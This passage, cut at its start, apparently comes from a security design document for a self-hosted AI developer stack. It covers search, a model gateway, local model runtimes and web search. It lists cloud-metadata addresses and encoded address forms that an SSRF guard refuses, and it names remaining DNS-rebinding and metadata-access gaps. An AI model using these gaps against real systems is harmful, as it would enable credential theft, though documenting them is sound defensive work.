  (a UUID), its title and Open WebUI's snippet go to the page, as text (capped, control characters dropped, at most
  20). The query is at most 64 characters; a few searches a second at most. If it fails, the page offers Chat's own
  search box instead.
- **Git** (repositories, issues and pull requests of the built-in git server) comes from Forgejo's search API, asked by the
  web app server (`GET /api/search/git`) with a read-only token that only the web app container has; [The built-in git
  server](#the-built-in-git-server-forgejo) says how it gets there and what is searched. If it fails, the page offers
  one *Search in Git* entry, which opens the Git tab.
- **Settings and docs.** `GET /api/search/index` returns the Settings page's sections and settings (titles and
  one-line summaries from `catalog/settings-layout.tsv` and `catalog/settings.tsv`: never a value of `.env`) and an
  index of README.md and `docs/*.md` (headings, GitHub's anchors, a line of text each) built when the web app's image
  is built (`portal/Dockerfile`, stage `docs`; `compose.portal-docs.yaml` gives BuildKit this checkout as a named
  context, and BuildKit sends only the files the Dockerfile names — never `.env`, `.state` or `backups/`). `./stack`
  adds that file wherever Docker Compose reads `additional_contexts` (2.17 or newer: every Compose this version runs
  with, since it needs 2.24.4 — `./stack setup` and `./stack update` stop on an older one); a web app built without it
  has an empty docs index, and the search says so. A docs result opens the section on github.com in a new tab
  (`noopener,noreferrer`) — a link you click, like the release notes' — at your release's tag.
- **Matching is linear.** Every query and candidate is capped (64 and 256 characters, 5,000 candidates per search)
  and matched by one greedy pass plus a Knuth–Morris–Pratt substring search (`static/fuzzy.js`, the Code palette's
  algorithm); no regular expression is built from input (a test checks the web app's scripts for `new RegExp`), and
  unit tests time hostile inputs (5,000 near-miss candidates of 1 KiB, a 200,000-character title); so does the e2e
  suite in Chromium. The docs index is built from this repository's files with string operations only.
- **Over remote access** Activity and search work as locally (they read nothing a remote session could not see on
  Home and in Settings already); the Code tab's frame answers only where the Code page is allowed there.

## Experiential Labs

An optional gateway (`lib/explabs.sh`; README › *Optional: Experiential Labs*), off unless `.env` holds
`EXPLABS_API_KEY`. Without it nothing contacts the gateway, and no `xl/…` model exists.

- **Where requests go.** A prompt to an `xl/<id>` model goes from LiteLLM to `https://api.experientiallabs.ai/v1`
  (Chat Completions, extended thinking included; its Responses API, `/v1/responses`, for a call LiteLLM moves there:
  an id it takes for GPT-5.4 or later, with a reasoning effort and function tools — Claude Code with thinking, Chat
  with tools and an effort) and from there to whichever provider the gateway routes
  that call to — its own Experiential Cloud, another hosted provider, or your own provider account connected there
  (BYOK); the answer's `x-gateway-provider` header names it. Besides the calls themselves, `./stack` makes these GET
  requests, all free (setup and Settings, which wait about 100 s at most, up to about 130 s for a new key: its check,
  then the details — a background read to stop first adds up to 10 s, another read holding the lock up to 30 s;
  `./stack up` at most every 12 hours unless the last read failed or left a chosen model without details — in the
  background while it has a list read with the key `.env` holds, else waiting, up to about 100 s; the check of a new
  key makes the first alone):
  - `GET https://api.experientiallabs.ai/v1/models` **with the key** (on curl's stdin): the ids of the models this key
    may call — the OpenAI list, which carries nothing else. The web app makes this one too, once, for a new key typed
    in Settings, before the password ([a key checked in its form](#settings));
  - `GET https://api.experientiallabs.ai/api/models/<id>` **without the key**, one for each model `EXPLABS_MODELS`
    picks that the key may call (at most 40), side by side: that model in the gateway's public catalog — its
    deployments, each with its capabilities and list price, and the order the gateway tries them in. Its details are
    those of the deployment the gateway serves it on (the first active one of that order). The ids you chose are all
    this request says about you; no key and nothing else about you or this install goes there. An organisation's own
    models and aliases are not in it (HTTP 404), so they run fail safe.

  Joined by model id and cached in `litellm/explabs-models.tsv`. A request that times out, a name that does not resolve,
  a connection refused are each said as such in `./stack status`, and details read before for this key stay.
- **What is sent.** The request as Chat, the Code page or a LiteLLM client made it — your messages, tools, files you
  attached — minus the parameters the gateway's details say the model does not take (LiteLLM's `drop_params`, the
  model's `additional_drop_params`, and the hook `lib/litellm-hooks/bn_hooks.py`). A client's own fields pass as they
  came: Claude Code's user id, for one (LiteLLM sends it as `user`, which the gateway keeps as the call's attribution
  label, and a prompt-cache key made from it), as for OpenRouter. DevOS ADE adds nothing that names you or this install:
  no tags, no session header. The key is the only credential. LiteLLM calls the gateway through the OpenAI Python SDK,
  which adds its usual headers: `User-Agent: AsyncOpenAI/Python <version>` and `x-stainless-*` (the SDK's version and
  language, the Python runtime and its version, the operating system and CPU architecture of LiteLLM's container —
  `Linux`, `arm64` or `x64` —, the retry count and read timeout); nothing in them names you or this install. The two
  GETs above go with curl's own `User-Agent: curl/<version>`.
- **The key.** In `.env` (mode 600), changed only from this computer (Settings › Models & providers, policy `local`, or
  `./stack config set EXPLABS_API_KEY`, which asks without echo), checked with the gateway before it is stored. It
  reaches LiteLLM's environment (the config names `os.environ/EXPLABS_API_KEY`, never the value) and, when `./stack`
  reads the model list, curl's stdin (`curl_auth`: never a command line, a URL or a log). Nothing shows it back: the
  settings snapshot marks it set without any hint (secret code `S`), `./stack config get` refuses it, and no status
  line, error message, audit line, cache or file the web app reads holds it. `.state/explabs-key.sha256` (600) keeps a
  SHA-256 of it, only to tell whether the cached list was read with the key `.env` holds now. The web app, Open WebUI and
  the Code page never get it; an `EXPLABS_*` in your shell never reaches Docker Compose.
- **What is kept, and where.** LiteLLM keeps its usual metadata and spend for these calls (no prompt text unless
  `LITELLM_STORE_PROMPTS=true`). At the gateway, what is kept follows your Experiential Labs account's own settings:
  its request ledger keeps metadata (request id, model, provider, tokens, cost, times); prompt and response text only
  while its *capture_prompt_content* is on (the default for a Free organisation; off for Pro); its zero-data-retention
  routing (*require_zdr*, the account-wide switch) decides which providers may serve a call, and a provider's own
  retention applies to what it serves. Calls on your own provider key leave no content on the gateway. DevOS ADE sets
  none of these and sends no per-request `provider.zdr`: check them at platform.experientiallabs.ai before you send
  anything confidential.
- **Costs.** What LiteLLM books for a call is the cost the gateway reported for it (`usage.cost`), $0 when your own
  provider key paid for it (`usage.is_byok`: that provider bills you); the list prices in the config only price a
  reply that carries no cost. Budgets count it like any other spend.
- **Failing safe.** Without model details for the key in `.env` (the catalog could not be read, or has none for that
  model), each model is sent no sampling, penalty or logprob parameter, `response_format` or `reasoning_effort`; its
  tools and the output cap (as `max_tokens`) still go, and a model that cannot take them answers with a clear 400. `./stack status` says so — a
  call is never refused by DevOS ADE for want of details. The cap is never left out, with details or without (a model
  whose details name no cap field gets it as `max_tokens`), on Chat Completions and on a call LiteLLM moves to the
  Responses API (there, as `max_output_tokens`): it bounds what an answer can cost.

## The model browser

**Browse models** (Settings › Models & providers › *Browse models*; `portal/portal/model_browser.py`,
`lib/model_browser.sh`) searches what each provider offers. Every provider list is read **on the computer running DevOS
ADE, never in your browser, and never with a provider key held in the web app**:

- **Bedrock.** `ListFoundationModels`, `ListInferenceProfiles` and `GetInferenceProfile` run in a one-off container of
  the model gateway's image with the AWS sign-in LiteLLM itself uses (`.env`'s key or the instance role) — the same way
  the model check and the web-search probe already call AWS. All are read-only and free; the AWS key never reaches the
  web app. A key that may not list them is told so (the browser then shows the built-in catalog instead). The other
  regions are read the same way (`ListFoundationModels` in each region Bedrock has, in parallel, a few seconds each and
  45 seconds in all); a region your account has not turned on answers so and is counted, never retried. A model only
  another region offers is called in that region (its row says so: your prompts go there), so a policy that limits
  where data goes should leave it out, or not grant `bedrock:InvokeModel` there.
- **Models to view, not add.** The image, video, speech, embedding and rerank models of Bedrock and OpenRouter, which
  the pickers cannot run, are listed under each provider's "Not listed" line behind a closed "Show the N models to view
  only" button, with their kind and the price the provider states; they have no Add button, and the web app refuses
  their ids if one is sent to it (while the provider's list cannot be read, the web app cannot tell them apart).
- **Your application inference profiles.** Their ARN names your AWS account, so it never reaches the web app: the stack
  keeps each one in `.state/bedrock/app-profiles.tsv` (its folder mode 700, the file 600, not mounted into any
  container) and writes it only into the model gateway's config when you add the profile. The page and the web app see
  `app/<id>` and the profile's name; a profile id the stack has no ARN for is not rendered. Prices, context, tool use and
  image input come from the model gateway's own price map, not a network call.
- **Experiential Labs.** `GET /v1/models` with the key (on `curl`'s stdin, never a command line, URL or log — as
  `lib/explabs.sh` always reads it) gives the ids the key may call; the public catalog (`/api/models`, keyless, so
  nothing about you is sent) gives each model's price, context, tools and image input. The key stays in `.env` and
  reaches only LiteLLM and the gateway.
- **OpenRouter** is a public list (`GET https://openrouter.ai/api/v1/models`, no key), read by the web app server-side.

The stack writes the Bedrock and Experiential Labs lists to `.state/status/model-browser/` (read-only in the web app)
and the web app reads them field by field; each is cached about an hour and re-read in the background by the update
helper when the page asks (a free, read-only refresh, no password). **Adding or removing** a model is an ordinary
settings change: it goes through the same front door as every other (the web app password typed again, the update
helper, `./stack config apply`, the remote-access rules), writing `EXPLABS_MODELS`, `OPENROUTER_MODELS` or
`BEDROCK_MODELS`; only the model gateway is re-rendered and restarted. **Try it** makes one capped call on the setup key
(its budget counts it), shows the cost first, and refuses an expensive model — Opus included — without an explicit
confirmation.

## Local models

Local models (`./stack local-models`, Settings › Models & providers › Local models) download GGUF files from Hugging
Face and run them in Docker Model Runner, Ollama, llama.cpp, LM Studio or vLLM on the computer (an Ollama of yours, or
DevOS ADE's own Ollama, llama.cpp, LM Studio or vLLM: Runtimes, below).

- **Only Hugging Face.** Repo and quantization names are validated (`org/name`, a quant tag) in the web app, the update
  helper and the CLI before anything runs; a URL or path is refused. The web app works out a download's size, license and
  tool support itself from Hugging Face's public API, never from the page, and the helper request has fixed, regex-checked
  fields (`local-pull`, `local-remove`) behind the web app password, with rate limits.
- **Pause and Cancel** need no password: they only ever stop the running download (Cancel also deletes an unfinished
  download's part, never a model that downloaded whole: that is Remove's, with the password). `POST
  /api/local-models/stop` keeps every other door of a change (the web app session, `X-Requested-With`, same origin, the
  remote-admin rule, a bounded body, a rate limit) and writes a `local-stop` request whose only field is the op (`pause` or
  `cancel`); the helper accepts it with no `auth` and nothing else in it, counts it on its own (one a second at most), and
  runs `./stack local-models pause|cancel`. Resume is a download again, with the password.
- **The token.** The optional Hugging Face token is a secret like the others. It is only given to the runtime's
  environment on the host for a download: never an argument, a URL, a log or the web app. For an MLX download,
  `lib/hf_fetch.py` hands it to curl on stdin as an `Authorization` header for huggingface.co; curl does not send a custom
  `Authorization` header on to the other host a download redirects to (Hugging Face's CDN), and https is required for every
  hop (`--proto =https --proto-redir =https`). Whether Docker's `docker model
  pull` honors it for gated repos is not documented; if it does not, a gated model fails with a message saying so.
- **MLX (Apple silicon).** `mlx_lm.server` runs as a launchd user agent bound to 127.0.0.1, offline
  (`HF_HUB_OFFLINE=1`: it can never fetch anything itself), in a uv environment of this stack's own with `mlx-lm`
  pinned and hash-locked (`catalog/mlx-requirements.lock`; never below the line that gates CVE-2026-5843, where an old
  mlx-lm ran the Python file a model's `config.json` named). `--trust-remote-code` is never passed; before a download a
  repo with `model_file` or `auto_map` in its `config.json`, or with any `.py` file, is refused, and no `.py` file is
  ever fetched. The vet resolves and prints the commit it checked, and writes that commit's file list (each file's size, the
  SHA-256 of a large file, the git blob id of a small one); the download (`lib/hf_fetch.py`) is pinned to that commit, so a
  push between the check and the download is never fetched, takes only the listed paths (one that could leave the snapshot
  folder refuses the whole list), and checks every file against its hash before it is renamed into place: one that does not
  match is deleted and the download fails. An unfinished file is a `.part` that is never served. After the download the snapshot's `config.json` (and the absence of any `.py` file) is checked again on disk before the model is registered or served; a failure deletes the download and says so. The commit is kept in the registry and shown in Settings. The Hugging Face token is only in the download's environment, never the server's. Its API is
  unauthenticated: only the model gateway talks to it. Docker Model Runner needs Docker Desktop 4.71.0 or newer (the
  fix for its MLX backend).
- **The runtime.** llama.cpp parses model files, and has had GGUF-parsing vulnerabilities: keep Docker Desktop or the
  plugin, and Ollama, current, and download from authors you trust. Docker Model Runner's API is unauthenticated (host
  port 12434 on Docker Engine); do not expose it, nor Ollama's 11434, beyond this computer and the model gateway.
- **Runtimes DevOS ADE installs (Ollama; `lib/runtimes.sh`).** What is installed is pinned by this release and nothing
  else: on a Mac Ollama's `ollama-darwin.tgz` of the version in `catalog/runtimes.pins`, from github.com over https only
  (also after its redirect), checked against the SHA-256 pinned beside it before it is unpacked (a mismatch deletes it);
  the archive is refused whole if any member is not a plain file, a folder or a symlink to a name beside it (an absolute
  path or a `..` anywhere, a link whose target has a `/`, a hard link, a device or a FIFO), and it is unpacked as the
  user (no owner kept). It runs as a
  launchd user agent of this stack (`dev.devos.ade.ollama.<a checksum of the stack's folder>`, a mode-600 plist that
  exists only while it should run), as the user, never root, bound to 127.0.0.1:11434, with its own models folder and
  HOME in `.state/runtimes/ollama` (never your `~/.ollama`) and Ollama's cloud features off (`OLLAMA_NO_CLOUD=1`).
  Listening on loopback, Ollama itself refuses a request whose Host is not a loopback name (DNS rebinding) and a
  cross-origin request from a page it does not allow. On Linux it is Ollama's image pinned by digest, in the "ollama"
  profile only while installed, with every capability dropped and no-new-privileges, publishing nothing: it is on
  "ollama" (internal: the model gateway and Ollama only) and "ollama-out" (its way to Hugging Face for a pull, shared
  with its gate only). There it listens on the container's addresses, which turns Ollama's own Host check off, so
  `ollama-gate` (the pinned Caddy, unprivileged, read-only, `caddy/ollama-gate.caddy`) publishes 127.0.0.1:11434 and
  forwards only requests for 127.0.0.1 or localhost; any other name is 403 (`tests/caddy-validate.sh` runs it in front
  of a stub). Install, Start, Update and Uninstall take the web app password and go through the update helper as a
  `local-runtime` request with fixed, regex-checked fields (the op, and the id `ollama`); Stop, Cancel and the log are a
  password-less `local-runtime-stop` request (they only stop something or read its log), each with the web app's other
  doors and its own rate limit. The log the web app shows is the last lines of Ollama's own log, printable characters
  only. An Ollama that already answers on 127.0.0.1:11434 and is not this stack's is never installed over, stopped or
  removed. Uninstall deletes its folder (or its container and volume) with every model in it, after taking those models
  out of the model gateway.
- **llama.cpp** (`lib/runtimes.sh`, the second runtime DevOS ADE installs). On a Mac llama.cpp's
  `llama-<build>-bin-macos-<arch>.tar.gz` of the build in `catalog/runtimes.pins`, from github.com over https only,
  checked against the SHA-256 pinned beside it and unpacked under the same archive rules as Ollama's; it runs as a launchd
  user agent of this stack (mode-600 plist, as the user) bound to 127.0.0.1:11438. On Linux llama.cpp's server image
  pinned by digest (`server-<build>`, or `server-cuda-<build>` with the NVIDIA GPUs), in the "llamacpp" profile only
  while installed, read-only, every capability dropped, no-new-privileges, as your user (root only where Docker's root is
  you, or ./stack runs as root), and publishing no port: its only network is "llamacpp" (internal: the model gateway and
  it), and its models and settings are mounted read-only. llama.cpp does not check the Host a request names, so neither
  way relies on that: it requires an **API key** for everything but `/health` (`--api-key-file`; 32 random bytes made at
  install in `.state/runtimes/llamacpp/etc`, mode 700, never in the plist, an argument, a log or the web app), which a web
  page pointing a name at this computer (DNS rebinding) cannot know. The model gateway's generated config carries it as
  that model's `api_key` (readable by that config's readers on this computer); `./stack`'s own requests send it from a
  mode-600 header file (`curl -H @file`). Its web UI is off (`--no-ui`), CORS is limited to localhost
  (`--cors-origins localhost`), it fetches nothing itself (no `-hf`: `LLAMA_CACHE` is in its own folder and the models
  are files it is given), and it loads only the files `presets.ini` names, which the stack writes from its own record:
  each a path under its own `hub/` folder, checked to contain no `..`. The download (`lib/hf_fetch.py`, the MLX
  downloader) takes only that quantization's `.gguf` files from the commit it checked (never a vision projector), each
  checked against the SHA-256 Hugging Face lists before it is used; a split model whose parts are not all listed is
  refused.
- **LM Studio** (`lib/runtimes.sh`, the third runtime DevOS ADE installs; Apple-silicon Macs, and Linux: see the end of this entry). It is not open source:
  its archive (`<version>-darwin-arm64.full.tar.gz` of the version in `catalog/runtimes.pins`) comes from
  llmster.lmstudio.ai over https only and is checked against the SHA-512 pinned beside it before anything is unpacked.
  It is a bundle of about 40,000 files (Node, Python and llama.cpp backends), so its links may point up and back into
  its own tree; one that points out of it, an absolute path, a `..` in a name, or anything but files, folders and links
  refuses the whole archive. LM Studio's own installer (`llmster bootstrap`) then runs once, as the user, with the
  stack's `.state/runtimes/lmstudio/home` (mode 700) as its home, so it never writes to your `~/.lmstudio` or the LM
  Studio app's settings; what it starts is stopped, and from then on a launchd user agent of this stack (mode-600
  plist, as the user) runs `lib/lmstudio-agent.sh`, which starts llmster from the place its installer recorded (only
  inside that home; resolved at install) and its server with `--bind 127.0.0.1`, without CORS, on a port chosen free at
  each start. `lms` is always pointed at this instance's own server file (`LMS_API_SERVER_INFO_PATH`), never at an LM
  Studio app on the same Mac. Its updates are off (`LMS_DAEMON_DISABLE_UPDATES`): it runs the version pinned. (Its
  installer runs without that setting, which would make it install nothing; it installs the archive already checked.)
  **Its gate.** LM Studio's server has no key that can be set from outside its app, it does not check the Host a request
  names, and its API can download a model, load one and read its log, so a web page that points a name of its own at
  this computer (DNS rebinding: the page is then same-origin, and no CORS stops it) could use it. 127.0.0.1:11439, the
  only address DevOS ADE gives out, is therefore a gate (`lib/lmstudio-gate.py`, standard-library Python run with `-I`,
  started by the agent once LM Studio answers): it lets a request through only when its Host is 127.0.0.1, localhost or
  host.docker.internal (the model gateway's) at 11439, it carries the key made at install (`etc/api-key`, 64 hex
  characters, mode 600, in folders of mode 700; compared in constant time; never on a command line or in a log: the
  model gateway's config and `./stack`'s own requests, by `curl -H @etc/auth.hdr`, have it), and it asks for the
  OpenAI-compatible API (`/v1/...`) or the list of loaded models; LM Studio's own download, load, log and chat API is
  refused, as is a path with a `..` or `.` segment, `//` or `%`. One request per connection; a chunked request body is refused (411), a
  body over 64 MB too; the key is removed before the request goes on, and the gate logs nothing. **What is left:** LM
  Studio's own port (127.0.0.1, a new one at each start) has no key, so a program of any user on this Mac can use it,
  and a rebinding page that found it by scanning ports could too. Keep LM Studio stopped when you do not use it, and
  remove it if that matters more to you than having it. It is given only the files downloaded for it (each checked as
  for llama.cpp, from the commit checked), by link: `lms import --symbolic-link`, each path a snapshot of its own `hub/`
  folder checked to contain no `..`. Uninstall stops it and deletes its folder, its key and every model in it.
  **On Linux** the archive is the one for this processor (`<version>-linux-x64.full.tar.gz`, x86-64 with AVX2, or
  `-linux-arm64`), from the same server over https only and checked against its own pinned SHA-512 and size under the same
  archive rules. LM Studio is never in an image: `lmstudio/Dockerfile` builds, on this computer, a Python image with two
  libraries (the base the web app uses, pinned by digest), holding `lib/lmstudio-agent.sh` and the gate, the same files a Mac
  runs. LM Studio's installer runs once in that image with **no network** (`--network none`), every capability dropped,
  no-new-privileges, a read-only root, as your user (root only where Docker's root is you), with the unpacked archive
  mounted read-only and `.state/runtimes/lmstudio/home` (mode 700) as its home; the archive and the unpacked copy are then
  deleted, and the install is refused unless the installer put llmster at `llmster/<the version pinned>`. The service
  (`lmstudio`, in its own profile while installed) is read-only but for that home and `/tmp`, with every capability dropped,
  no-new-privileges, as your user, publishing no port, on the internal network "lmstudio" with the model gateway alone:
  it reaches nothing outside it. Its models and its key (`etc/`) are mounted read-only. Its gate listens on 0.0.0.0:8080
  inside that network and lets through only the Host `lmstudio:8080` (the model gateway's) and `127.0.0.1:8080` (its own
  health check), with the key as above; LM Studio's own server stays on the container's loopback. **What is left:** any
  other container put on that network could reach the gate (it has the key's protection only), and, as on a Mac,
  LM Studio's own server (127.0.0.1 inside the container) has no key. It runs on the CPU: the CUDA and Vulkan backends in
  the archive are not wired.
- **vLLM** (`lib/runtimes.sh`, the fourth runtime DevOS ADE installs; Linux only). vLLM's own image pinned by digest
  (`vllm/vllm-openai-cpu:v<version>-x86_64`, or `vllm/vllm-openai:v<version>` with the NVIDIA GPUs:
  `compose.vllm-gpu.yaml`), in the "vllm" profile only while it serves a model (installed with none, it has no
  container), with a read-only root (a tmpfs `/tmp` of at most 2 GB and its own cache folder are its only writable
  places; `/tmp` allows exec, since vLLM compiles its kernels there with Triton at its start and loads them), every
  capability dropped, no-new-privileges, at most 4096 processes, as your user (as llama.cpp), and publishing no port: its
  only network is "vllm" (internal: the model gateway and it). It is offline (`HF_HUB_OFFLINE`, `TRANSFORMERS_OFFLINE`)
  with its usage reports off (`VLLM_NO_USAGE_STATS`, `DO_NOT_TRACK`): it loads `/models/current`, a link the stack
  points at a snapshot it downloaded and checked, from its `hub/` folder mounted read-only, and fetches nothing. vLLM
  checks no Host either, so it requires an **API key** for its API (made at install as llama.cpp's: 32 random bytes in
  `.state/runtimes/vllm/etc`, mode 600, folders mode 700); it reads the key from `etc/serve.yaml` (mode 600, mounted
  read-only; never an argument), and the model gateway's generated config carries it. vLLM 0.32 does not print the key;
  should a later one (in the settings it lists at a start, say), every log DevOS ADE shows (Settings, Activity, setup's
  report of a service that did not come up) has any runtime's key replaced by `[its API key]`. Its `/health` takes no
  key and says only whether it is up. **No code of the model's own:** `trust_remote_code` is never set. A repo tagged
  `custom_code` or `mlx`, or with no `config.json` or no top-level `.safetensors`, is refused before anything is
  fetched; the download takes only its top-level `.safetensors`, `.json`, `.txt` and `.jinja` files and
  `tokenizer.model` (never a pickle such as `pytorch_model.bin`, nor a folder of other weights), from the commit
  checked, each checked against the hash Hugging Face lists; and a snapshot with a `.py` file, or a `config.json` that
  names code (`auto_map`, `model_file`) or cannot be read, is deleted and never served. **What is left:** safetensors
  weights are data, not code, but a flaw in the code that reads a model (vLLM's, PyTorch's, the tokenizer's) could still
  be reached by a crafted one, and could run code it writes in `/tmp`; the container's isolation above bounds what that
  code could reach. Remove deletes the model's folder (stopping vLLM first when it was the one served); Uninstall
  deletes its folder, its key, every model in it and its image.
- **Model servers** (any OpenAI-compatible address). The address is validated (no `user:password@`, no query), the API
  key is read from the terminal or Settings, handed to curl on stdin for the probe and written only as that model's
  `api_key` in the gateway's generated config (readable by that config's readers on this computer). Plain http to a public
  address is allowed with a warning; a self-signed certificate is trusted per server (`ssl_verify: false` for that
  server's models only, never global). Everything a server answers is untrusted data. Servers are probed about once a
  minute from the update helper (a GET of `/v1/models`).
- **The Settings form.** A candidate address is probed by the update helper on the host (never by the web app's container). **Check server of this computer** (localhost, `127.x.x.x`, `::1`) is read-only and carries no password: it is a `local-probe` request (`POST /api/local-models/probe`: the web app session, `X-Requested-With`, same-origin and remote-admin rules and the one-a-second rate limit, one owner-only request file with an address, trust, key and ref and no `auth`; the helper accepts no password-less request of any other kind, and a `local-server` request without a password is refused in every op), and every address guard below applies to it unchanged. It reaches this computer only: the web app refuses any other host, and the helper judges the address the probe is pinned to (so a name cannot resolve to loopback for the check and elsewhere for the request) and refuses anything but loopback. Checking another computer is a `local-server` probe, with the password — without it, a stolen web app session could use the host to map which addresses and ports on your network answer. Saving, removing, a key change and a model toggle are `local-server` requests: session and password, as before. The API key travels base64 in that one file, is read by `./stack local-models server apply` from a mode-600 file (never an argument), and is in no answer, status file or log. A stored key is sent only to that server's own saved address, whatever changed the address: `MODEL_SERVER_KEYS` stores `name=<16 hex>:key`, the hex being the start of the sha256 of the server's stored address (and `;trust`, so turning trust on for the same address also unbinds it). `msrv_key` returns the key only when that matches the server's current entry, so `./stack config set MODEL_SERVERS`, the web app's generic Settings row or a hand-edited `.env` that repoints a server leaves its key unused, out of the probe's curl config and out of the gateway's generated config; setup/apply logs "key cleared: the address changed" and the form shows it. A key saved before this binding (`name=key`) cannot be proven to belong to the address it has now, so it is not used: it is ignored and reported ("enter it again") rather than silently tied to whatever the address is today. `MODEL_SERVERS` stays changeable from the web app (policy `edit`): the form that owns it is itself password-gated, the binding closes the credential-redirect, and what an address change can still do (point the gateway at another private or public host, with no key) is the same as adding a server.
- **Where a model server may not be (SSRF).** The probe runs on the host, so it must not become a way to reach cloud metadata
  (ADE also runs on cloud VMs). One place judges an address (`lib/msrv_target.py`, `python3 -I`, standard library; no python3
  means refused): a canonical IP literal is used as it is, a numeric-looking host that is not in standard form (octal,
  hex, short, decimal or leading-zero forms, which curl and getaddrinfo read as another address) is refused with "write
  the address in standard form (e.g. 192.168.1.20)", and a name is resolved with getaddrinfo and EVERY address is checked.
  Whoever asks, link-local (169.254.0.0/16, fe80::/10), multicast, broadcast, reserved (240/4), 0.0.0.0/8, the unspecified
  address, 100.100.100.200, fd00:ec2::254 and the names metadata.google.internal, metadata.azure.internal and
  instance-data are refused ("no model server lives there"), and so is any IPv6 address that wraps a refused IPv4 one
  (IPv4-mapped, IPv4-compatible, 6to4, Teredo's server and client, NAT64 64:ff9b::/96 and 64:ff9b:1::/48). Loopback and
  private addresses (10/8, 172.16/12, 192.168/16, 100.64/10 Tailscale, fd00::/8) stay allowed; only localhost, 127/8 and
  ::1 mean this computer (reached from the gateway as host.docker.internal; there is no 0.0.0.0 mapping). The probe is
  pinned to the checked address (`--resolve`), redirects are not followed, and the check repeats on every probe (about
  once a minute).
  **Fail closed:** a server is registered in the gateway only when its latest check validated its address (a DNS
  failure, a number in a non-standard form, a refused address, or no check yet registers nothing); a validated server
  that does not answer stays registered and its models say "UNAVAILABLE" with the reason. An http server is given to the
  gateway by its checked IP address (the name is kept for display), so the gateway calls exactly what was checked; an
  https server is given by name (the certificate and SNI need it), so its name is re-checked every minute and a server
  whose name starts resolving to a refused address is taken out of the gateway at that check (a settings change that
  finds nothing to change defers this to the next config render, which also reads only validated servers).
  **What remains (https and DNS rebinding):** for an https server the gateway container resolves the name itself when it calls a model (an http server is given the checked address), so a hostile
  DNS server that answers the check and the gateway differently could, for up to a minute, aim a call at a metadata
  address. This is a low residual risk: the cloud metadata services and link-local endpoints speak plain http, not TLS, so a TLS handshake rebound onto one cannot complete and no request is delivered; private LAN addresses are allowed by design, so nothing new is reachable there; and the re-check every minute removes the server (`tests/test_local_models.sh`, the https re-probe test). Not re-architected on purpose: pinning needs the name for SNI and the certificate check. A self-signed certificate trusted (`;trust`) on an address that is not private or loopback is warned about in the form and the CLI (it cannot be told apart from an impostor); it is a warning, not a block. The gateway container has no egress filter (unlike the Code and Chat sandboxes, which go through an egress
  proxy that refuses metadata): its access to 169.254.169.254 is NOT blocked by this stack. The owner chose the name;
  on EC2 enforce IMDSv2 with a hop limit of 1 (the default for new instances), which a container cannot cross. The response
  body of a probe is never shown: only its status class and the model ids parsed from it. Only the signed-in owner can
  add or change a server (the settings API: a session, the `X-Requested-With` header, a same-site origin and the web app
  password; `portal/tests/test_settings.py` test_apply_needs_session_header_origin_and_password and
  `portal/tests/test_local_models.py`); the Code and Chat sandboxes have no web app session or password.
- **The gateway** reaches the runtime at `host.docker.internal` (a host-gateway entry on the litellm service only), or
  DevOS ADE's own Ollama on Linux as `ollama:11434`, llama.cpp as `llamacpp:8080` and LM Studio as `lmstudio:8080`, each on an internal network of
  their own. A local model costs nothing and is capped
  at 4096 output tokens. The embedder stays Bedrock-only.

## Web search for Claude Code

Claude Code's WebSearch on Bedrock's and OpenRouter's models (`lib/websearch.sh`; README › *Web search for Claude
Code*): LiteLLM's web search interception runs the search, with the first backend you set up, else the built-in
SearXNG (the default, below); with `WEBSEARCH_BACKEND=off` (or the built-in one off and nothing else) nothing is
searched, and the hook (`lib/litellm-hooks/bn_hooks.py`) has WebSearch say so.

- **What is sent, and where.** Only the query (as the model wrote it; AgentCore takes 200 characters of it) goes to the
  backend: by default the built-in SearXNG, which passes it on to Startpage, Yahoo, Yep and Mojeek from this computer's
  internet address; or Amazon Bedrock AgentCore Web Search through your account's AgentCore gateway (SigV4-signed with
  LiteLLM's own AWS sign-in, https only, to the gateway's own `*.gateway.bedrock-agentcore.<region>.amazonaws.com`
  host: LiteLLM refuses to sign for any other), Tavily, Brave Search or Perplexity with your key, or your SearXNG. No message,
  file, tool result or anything about you or this install goes with it. What the search finds comes back into the
  model's context like a tool result, and so goes wherever that model's requests go. A Claude model on Bedrock decides
  what to search for (LiteLLM's own search tool, at most three follow-up model calls a request); for another vendor's
  model on Bedrock and OpenRouter's, the query is the one Claude Code's WebSearch was given. The Experiential Labs
  gateway searches by itself (its own fee, in the cost it reports): its models are not intercepted.
- **The keys and URLs.** `WEBSEARCH_TAVILY_API_KEY`, `WEBSEARCH_BRAVE_API_KEY`, `WEBSEARCH_PERPLEXITY_API_KEY`: in
  `.env` (600), changed only from this computer (policy `local`; `./stack config set` asks without echo), shown back as
  set with their last 4 characters at most. They reach LiteLLM's environment only (the config names
  `os.environ/WEBSEARCH_…`, never the value); a `WEBSEARCH_*` in your shell never reaches Docker Compose. The web app,
  Open WebUI and the sandbox never get them. `WEBSEARCH_AGENTCORE_GATEWAY` takes nothing but an AgentCore gateway's MCP
  URL; `WEBSEARCH_SEARXNG_URL` https, or http to a host of your own network (the webhook's rule).
  The SearXNG URL is shown only as `scheme://host/…` (Settings, `./stack websearch status`, what to do when it fails):
  never its `user:password@`, path or query, where a token may be. A search's error text is kept as the reason
  Settings and `./stack status` show; before it is kept (and again as it is read) every search key, the setup key and
  the SearXNG URL, whole or in parts, are taken out of it, since a backend may echo what it was sent.
- **AWS: what DevOS ADE does, and what it does not.** It never changes IAM or makes an AWS resource: the one-time setup
  (the gateway's service role, the gateway, its target, your key's permission) is commands `./stack websearch
  aws-setup` prints for your admin. With your key it makes only these calls: `sts:GetCallerIdentity` (who the key is,
  for those commands), `bedrock-agentcore:ListGateways` (the gateway, when none is set), the gateway's MCP
  `tools/list` (whether it answers your key) — all free, in a one-off container of LiteLLM's image
  (`lib/websearch_probe.py`, the same sign-in LiteLLM uses; it prints the account id, the IAM user or role name, the
  gateway URL and AWS's refusal, never a credential) — and the searches. Your key needs only
  `bedrock-agentcore:InvokeGateway` on that one gateway (and `ListGateways` to find it); the gateway's own role holds
  `bedrock-agentcore:InvokeWebSearch`. A gateway with IAM sign-in answers only keys allowed to use it: the setup never
  makes one open to anyone with its URL.
- **The checks.** Setup, a settings change and `./stack websearch check` make at most one search, through LiteLLM's
  `/v1/search` with the setup key (booked there); their answers (`.state/websearch/`, 700) hold the status, the
  account id, the IAM user or role name and the gateway — never a key — and `litellm/web-search.json` (644, read by
  LiteLLM's hook and the web app) the backend, its price, the status and what to do.
- **Costs.** Each search is booked on the key of the request that searched, at the backend's price per search (the
  hook registers it with LiteLLM: AgentCore's $0.007005, the list prices of the others, $0 for SearXNG, yours or the
  built-in one), and counts against that key's budget like model spend.
